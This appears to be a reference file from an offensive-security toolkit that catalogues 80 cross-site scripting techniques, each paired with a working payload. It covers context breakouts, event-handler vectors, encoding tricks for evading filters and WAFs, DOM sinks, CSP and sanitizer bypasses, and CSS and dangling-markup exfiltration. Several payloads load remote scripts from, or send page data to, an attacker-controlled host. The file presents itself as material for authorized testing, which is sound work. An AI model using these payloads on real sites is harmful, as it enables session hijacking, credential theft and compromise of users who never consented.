# XSS Technique Catalog (70+)

The core of this skill. Each entry (`▸`) is a distinct technique with a payload and
when to use it. Grouped A–H. Foundation is PortSwigger; advanced entries draw on mXSS
research, CSP-bypass literature, and real bounty writeups. Replace `alert(1)` with a
scoped PoC (`print()`, `document.domain`, a same-origin beacon) in client work.

> Count check: §A 12 · §B 12 · §C 10 · §D 14 · §E 12 · §F 7 · §G 7 · §H 6 = **80**
> distinct techniques. Use the ones that fit your context; see
> `02-contexts-and-breakouts.md` to pick.

---

## §A — Context breakout techniques

**▸ A1. Fresh tag injection (HTML text node).** `<` survives in element content.
```html
<svg onload=alert(1)>
```

**▸ A2. Quoted-attribute breakout.** Close the quote + tag, inject a tag.
```html
"><img src=x onerror=alert(1)>
```

**▸ A3. In-attribute event injection (no tag breakout).** Quote survives but `<`/`>`
are encoded — stay in the tag, add a handler.
```html
" autofocus onfocus=alert(1) x="
```

**▸ A4. Attribute-name injection.** Input lands where an attribute name goes.
```html
onpointerover=alert(1) autofocus tabindex=1
```

**▸ A5. Unquoted-attribute breakout.** Space/tab/newline terminates the value.
```html
x onmouseover=alert(1)
```

**▸ A6. JS string breakout (in `<script>`).** Close the string, add a statement.
```js
'-alert(1)-'      ";alert(1);//      '}alert(1);{'
```

**▸ A7. `</script>` close from inside JS.** HTML tokenizer beats JS string parsing.
```html
</script><svg onload=alert(1)>
```

**▸ A8. Template-literal injection.** Inside `` `...` `` no string breakout needed.
```js
${alert(1)}
```

**▸ A9. HTML-comment breakout.**
```html
--><svg onload=alert(1)>
```

**▸ A10. RCDATA/raw-text close.** Escape `<title> <textarea> <style> <xmp> <noscript>
<noembed> <iframe>`.
```html
</textarea><svg onload=alert(1)>
```

**▸ A11. `srcdoc` nested-HTML context.** `<iframe srcdoc>` is a whole HTML document
(entity-encode the inner markup once).
```html
<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">
```

**▸ A12. Nested JS-in-attribute breakout.** Inside `onclick="f('HERE')"` the value is
HTML-decoded then JS-parsed, so HTML entities for quotes work.
```
&#39;);alert(1)//
```

---

## §B — Tag & event-handler vectors

Use when you can inject a tag but `<script>` is stripped or CSP blocks inline
`<script>` differently than event handlers (it usually blocks both, but filters often
only blacklist `script`).

**▸ B1. `<img onerror>`** — fires on broken image, no interaction.
```html
<img src=x onerror=alert(1)>
```

**▸ B2. `<svg onload>`** — fires on load, very short, survives many filters.
```html
<svg onload=alert(1)>
```

**▸ B3. `<body onload / onpageshow>`** — when you control a top-level body-ish sink.
```html
<body onload=alert(1)>  <body onpageshow=alert(1)>
```

**▸ B4. `<input autofocus onfocus>`** / `<select>`/`<textarea autofocus onfocus>` —
auto-fires via autofocus, no click.
```html
<input autofocus onfocus=alert(1)>
```

**▸ B5. `<details open ontoggle>`** — fires when the element renders open.
```html
<details open ontoggle=alert(1)>
```

**▸ B6. `<video>/<audio>/<source> onerror`** — media error handlers.
```html
<video src onerror=alert(1)>
<audio src onerror=alert(1)>
```

**▸ B7. `<marquee onstart>` / `<style onload>` / `<object data>`** — lesser-blacklisted
handlers.
```html
<marquee onstart=alert(1)>
<style onload=alert(1)></style>
```

**▸ B8. `<iframe src=javascript:>`** — JS-URL navigation, no click.
```html
<iframe src=javascript:alert(1)>
```

**▸ B9. `<a href=javascript:>` + autofocus/accesskey** — needs activation; force it.
```html
<a href=javascript:alert(1) autofocus>x</a>
<a href=javascript:alert(1) accesskey=X>x</a>  <!-- Alt/Alt+Shift+X -->
```

**▸ B10. `<form><button formaction=javascript:>`** — submit-time JS URL.
```html
<form><button formaction=javascript:alert(1)>x
```

**▸ B11. `<math>`/`<svg>` foreign-content handlers** — `<svg><animate onbegin>`,
`<svg><set onbegin>`.
```html
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
```

**▸ B12. `<meta http-equiv=refresh>` data-URL** — script-less navigation to a JS/HTML
payload (bypasses some handler blacklists).
```html
<meta http-equiv=refresh content="0;url=javascript:alert(1)">
```

---

## §C — Script execution without the "normal" characters

When `()`, quotes, spaces, or alphanumerics are filtered.

**▸ C1. Parenthesis-less via `throw` + `onerror`.** Set `window.onerror` to the
function, then throw the args.
```js
onerror=alert;throw 1
onerror=eval;throw'=alert\x281\x29';
```

**▸ C2. Tagged-template call (no parens).** `` fn`str` `` invokes `fn`.
```js
alert`1`
```

**▸ C3. `setTimeout`/`setInterval` with a string.** Executes the string as code.
```html
<svg onload=setTimeout`alert\x281\x29`>
<img src=x onerror="setTimeout('alert(1)')">
```

**▸ C4. `location` / `location.href` assignment to a JS URL.**
```js
location='javascript:alert(1)'
```

**▸ C5. `eval(name)` / `location=name`.** Put code in `window.name` (you set it from
the opener), reference it with no quotes/alnum of the payload itself.
```js
eval(name)       // name = "alert(1)"
```

**▸ C6. `Function`/`constructor.constructor`.** Build a function dynamically.
```js
[].constructor.constructor('alert(1)')()
Function('alert(1)')()
```

**▸ C7. Dynamic `import()`.** Pull remote module (also a CSP/SRI consideration).
```js
import('//‹YOUR-HOST›/x.js')
```

**▸ C8. JSFuck / no-alphanumeric JS.** Encode entirely in `[]()!+`.
```js
[][(![]+[])[+[]]...]   // generator: jsfuck.com
```

**▸ C9. `String.fromCharCode` / `atob` reconstruction.** Avoid literal banned strings.
```js
eval(String.fromCharCode(97,108,101,114,116,40,49,41))
eval(atob('YWxlcnQoMSk='))
```

**▸ C10. Property-access obfuscation.** Dodge `.`/keyword filters.
```js
window['al'+'ert'](1)
top[/al/.source+/ert/.source](1)
```

---

## §D — Encoding & obfuscation (defeats blacklists/parsers)

The browser decodes in a defined order per context; a filter that decodes differently
(or once) is bypassable.

**▸ D1. HTML entity encoding in attributes.** Event-handler values are HTML-decoded.
Works decimal/hex, with or without trailing `;`, zero-padded.
```html
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">
<a href="&#106;avascript:alert(1)">     <!-- j = &#106; -->
```

**▸ D2. Double URL-encoding.** When a proxy/WAF decodes once but the app decodes twice.
```
%2522%253E%253Csvg...    (→ %22%3E%3Csvg → "><svg)
```

**▸ D3. Unicode escapes in JS (`\u`).** Inside script, identifiers/strings accept
`\uXXXX` and `\u{...}`.
```js
alert(1)
eval('alert(1)')
```

**▸ D4. Hex / octal escapes in JS (`\x`, `\NNN`).**
```js
eval('\x61lert(1)')
```

**▸ D5. HTML named entities for structural chars.** `&colon;`, `&NewLine;`, `&Tab;`,
`&lpar;`, `&rpar;` decode inside attributes.
```html
<a href="javascript&colon;alert&lpar;1&rpar;">x</a>
```

**▸ D6. Mixed/uppercase case.** HTML tags & attributes are case-insensitive.
```html
<ScRiPt>alert(1)</sCrIpT>
<IMG SRC=x OnErRoR=alert(1)>
```

**▸ D7. Whitespace & control chars inside tags.** Tab(`\x09`), newline(`\x0a`),
formfeed(`\x0c`), CR(`\x0d`), and `/` all separate the tag name/attrs.
```html
<svg/onload=alert(1)>
<svg%0aonload=alert(1)>
<img/src=x/onerror=alert(1)>
```

**▸ D8. Null byte / junk to split tokens.** Some parsers ignore `\x00`; WAFs may key on
exact strings.
```html
<scri\x00pt>alert(1)</script>
```

**▸ D9. Comment insertion.** Split banned keywords with JS `/**/` or HTML quirks.
```js
al/**/ert(1)
```

**▸ D10. Backslash scheme obfuscation.** `\` tolerated in some URL schemes/paths.
```
java\tscript:alert(1)
```

**▸ D11. Over-long / alternate UTF-8 & charset tricks.** If the response charset is
attacker-influenced or unset, use **UTF-7** (legacy), **ISO-2022-JP**, or overlong
sequences so your bytes become `<`/`>` after decoding. (`G`-section detail.)
```
+ADw-script+AD4-alert(1)+ADw-/script+AD4-   (UTF-7)
```

**▸ D12. Decimal/hex entity without semicolon in URL context.** Browsers accept
`&#106` (no `;`) to form `j` in `javascript:`.
```html
<a href="&#106&#97vascript:alert(1)">x</a>
```

**▸ D13. Protocol-relative & data URIs.** Smuggle payload via `data:`/`//`.
```html
<iframe src="data:text/html,<script>alert(1)</script>">
<script src=//‹YOUR-HOST›/x.js></script>
```

**▸ D14. Surrogate/homoglyph & `\u{...}` code points.** Build identifiers that regex
filters don't recognize as keywords.
```js
window['\u{61}lert'](1)
```

---

## §E — DOM / client-side techniques

Full detail in `06-dom-xss.md`; these are the catalog entries.

**▸ E1. `document.write` sink.** Source (hash/param) concatenated into `document.write`.
```
#<img src=x onerror=alert(1)>
```

**▸ E2. `innerHTML`/`outerHTML`/`insertAdjacentHTML` sink.** Note: `innerHTML` does
**not** run `<script>`; use `<img onerror>`/`<svg onload>`.
```html
<img src=x onerror=alert(1)>
```

**▸ E3. `location`/`hash`/`search` → sink.** Classic DOM source into a sink.
```
https://site/#name=<img src=x onerror=alert(1)>
```

**▸ E4. `eval`/`setTimeout`/`Function` DOM sink.** JSON or config from URL eval'd.
```
?data=alert(1)
```

**▸ E5. jQuery sinks.** `$(sel)` with attacker HTML, `.html()`, `.append()`,
`.before()`, `$.parseHTML`, `.attr('href', jsurl)`.
```js
$('#x').html(location.hash.slice(1))
```

**▸ E6. `postMessage` XSS.** Listener with no/weak `event.origin` check writing to a
sink. Host a page that `postMessage`s a payload. (`06`.)

**▸ E7. DOM clobbering.** Inject named elements (`id`/`name`) to overwrite JS globals
the app trusts (e.g. `window.config`, `CONFIG.url`), steering it into a sink. Great
when script injection is blocked but HTML attribute injection isn't. (`07`.)
```html
<a id=x href="javascript:alert(1)"></a><a id=x name=y>
```

**▸ E8. Prototype pollution → DOM XSS.** Pollute `Object.prototype` (via a vulnerable
merge/parse) with a gadget property (`innerHTML`, `src`, `srcdoc`, config options)
that a library later reads into a sink. (See `prototype-pollution` skill when built;
XSS-side gadget detail in `08`/`06`.)
```
?__proto__[innerHTML]=<img/src/onerror=alert(1)>
```

**▸ E9. Client-side template injection (AngularJS/Vue).** Template engine evaluates
your expression even when `< >` are encoded. (`08`.)
```
{{constructor.constructor('alert(1)')()}}
```

**▸ E10. `window.name` persistence source.** Survives cross-navigation; feed a sink or
`eval(name)`.

**▸ E11. Storage-driven DOM XSS.** `localStorage`/`sessionStorage` value (attacker-
settable via another bug) read into a sink on later loads.

**▸ E12. Hashchange / history sinks.** `onhashchange` handler routes `location.hash`
into `innerHTML`/router that renders markup.

---

## §F — Scriptless & CSP-era techniques

For when inline JS is blocked (strict CSP) but markup/CSS injection is possible.

**▸ F1. Dangling-markup injection.** Unterminated `src`/`href`/`background` swallows
the following HTML (incl. CSRF tokens) up to the next quote and exfiltrates it.
```html
<img src='//‹YOUR-HOST›/log?
```

**▸ F2. CSS attribute-selector exfiltration.** Leak a secret char-by-char via
`input[value^="a"]{background:url(//host/a)}` style injection.

**▸ F3. CSS `@import` / font-face callbacks.** Chain external CSS loads to leak and
to bypass some `style-src` setups.

**▸ F4. Form-action hijack.** Inject a `<form action=//host>` (or `<base>`) so the
victim's credentials/CSRF submit to you (needs missing `form-action`/`base-uri` CSP).

**▸ F5. `<base href>` injection.** Repoint relative script/resource URLs to your host
(needs missing `base-uri`). Turns any later relative `<script src>` into your code.

**▸ F6. Meta-refresh / window-name exfil.** Script-less navigation carrying stolen
data in the URL.

**▸ F7. Resource-timing / lazy-image oracles.** Boolean exfiltration when only markup
is allowed.

---

## §G — Delivery, charset & content-type techniques

**▸ G1. Force GET from POST (and vice-versa).** Reflections that only occur for one
method; some frameworks accept either. Enables a shareable link.

**▸ G2. Header-reflected XSS.** `Referer`, `User-Agent`, `X-Forwarded-Host`,
`Origin`, custom headers echoed into HTML. Deliver via a page you control that sets
them (or a request-smuggling/cache chain).

**▸ G3. Cookie-reflected XSS.** A cookie value echoed into HTML; set it via another
XSS, a sibling-domain bug, or `document.cookie` to make it stored-like.

**▸ G4. MIME-sniffing XSS.** Response without `X-Content-Type-Options: nosniff` and a
sniffable/`text/plain`/`text/html`-ish body (e.g. an upload or error) rendered as
HTML. Put markup in the body.

**▸ G5. Charset-confusion XSS.** Response charset unset or attacker-influenced →
inject **UTF-7**/**ISO-2022-JP** bytes that become tags after decoding (`D11`).

**▸ G6. File-upload XSS.** Upload an **SVG**, **HTML**, or **polyglot** image (GIF/JPEG
with embedded `<script>`), or an XML/`.xht` that the app serves inline with an HTML-ish
content-type. Great for stored XSS on file hosts. (See `file-upload` skill.)
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>
```

**▸ G7. Markdown / rich-text XSS.** Markdown renderers that allow raw HTML, or
`[x](javascript:alert(1))` link schemes, or `img`/`title` attribute injection.

---

## §H — Protection-bypass / advanced

**▸ H1. Mutation XSS (mXSS).** Inert markup that becomes live on reparse — the engine
of sanitizer bypasses. (`07`.)
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```

**▸ H2. DOMPurify / sanitizer-specific bypass.** Namespace confusion
(`<svg>`/`<math>`/`foreignObject`), template-literal/comment regex bugs (e.g.
CVE-2025-26791 with `SAFE_FOR_TEMPLATES`), re-contextualization (GHSA-h8r8-wccr-v5f2).
Always fingerprint the sanitizer+version first. (`07`.)

**▸ H3. CSP bypass via JSONP.** Call an allowlisted JSONP endpoint whose callback you
control to run arbitrary JS. (`05`.)
```html
<script src="https://allowed.cdn/jsonp?callback=alert(1)//"></script>
```

**▸ H4. CSP bypass via `strict-dynamic` script gadget.** A trusted (nonced) script
that creates new scripts from DOM data propagates trust to your injected node. (`05`.)

**▸ H5. CSP bypass via `base-uri`/`<base>` + relative script.** Repoint relative
`<script src>` loads to your origin when `base-uri` is unset. (`05`/`F5`.)

**▸ H6. Polyglot payloads.** One string that executes across many contexts at once
(see `09-polyglots-and-payloads.md`) — ideal for spray-testing many parameters with a
single, high-coverage value.

---

## Choosing fast

- Know the context? → jump to the matching §A entry, then grab a §B vector.
- A character is filtered? → §D (encoding) and §C (no-char variants), then
  `04-waf-and-filter-bypass.md`.
- CSP present? → §H3–H5 and `05-csp-bypass.md`.
- Sanitizer present? → `07`.
- No server reflection? → §E and `06-dom-xss.md`.
- Blind/internal surface? → `10-exploitation-and-impact.md`.
